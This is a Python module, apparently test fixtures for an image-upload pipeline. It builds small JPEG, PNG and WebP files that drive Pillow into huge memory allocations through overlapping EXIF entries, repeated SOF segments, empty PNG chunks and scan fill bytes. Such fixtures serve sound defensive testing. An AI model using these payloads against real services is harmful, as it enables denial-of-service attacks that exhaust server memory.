"""Small files that made Pillow ask for hundreds of megabytes, each within the size limit of an
upload and past every check made before decoding."""
import struct
import zlib
from io import BytesIO

from PIL import Image

LIMIT = 10_000_000


def _photo(kind: str, **options) -> bytes:
    out = BytesIO()
    Image.effect_noise((1200, 900), 30).convert("RGB").save(out, kind, **options)
    return out.getvalue()


def _segment(marker: int, body: bytes) -> bytes:
    return b"\xff" + bytes([marker]) + struct.pack(">H", len(body) + 2) + body


def overlapping_exif(kind: str, entries: int, size: int) -> bytes:
    """An EXIF table where every entry is the same `size` bytes, and Pillow copies them each time."""
    table = struct.pack("<H", entries) + b"".join(
        struct.pack("<HHII", 0x9000 + n, 1, size, 8) for n in range(entries)) + bytes(4)
    exif = (b"II*\0\x08\0\0\0" + table).ljust(size + 14, b"\0")
    if kind != "JPEG":
        return _photo(kind, exif=b"Exif\0\0" + exif)
    photo = _photo(kind)
    segments = [_segment(0xE1, b"Exif\0\0" + exif[at:at + 65000]) for at in range(0, len(exif), 65000)]
    return photo[:2] + b"".join(segments) + photo[2:]


def repeated_sof() -> bytes:
    photo = _photo("JPEG")
    at = photo.index(b"\xff\xc0")
    frame = photo[at + 4:at + 2 + int.from_bytes(photo[at + 2:at + 4], "big")]
    again = _segment(0xC0, frame + b"\1\x11\0" * 21000)
    return photo[:2] + again * ((LIMIT - len(photo)) // len(again)) + photo[2:]


def empty_chunks() -> bytes:
    photo = _photo("PNG")
    chunk = struct.pack(">I", 0) + b"teSt" + struct.pack(">I", zlib.crc32(b"teSt"))
    return photo[:33] + chunk * ((LIMIT - len(photo)) // len(chunk)) + photo[33:]


def fill_bytes_in_a_scan() -> bytes:
    photo = _photo("JPEG")
    return photo[:-2] + b"\xff" * 8_000_000 + b"\0" + photo[-2:]


def crafted() -> dict[str, bytes]:
    return {
        "exif-jpeg": overlapping_exif("JPEG", 400, 1_000_000),
        "exif-png": overlapping_exif("PNG", 400, 1_000_000),
        "exif-webp": overlapping_exif("WEBP", 400, 1_000_000),
        "exif-jpeg-gigabytes": overlapping_exif("JPEG", 5000, 8_000_000),
        "sof": repeated_sof(),
        "png-chunks": empty_chunks(),
        "fill-bytes": fill_bytes_in_a_scan(),
    }
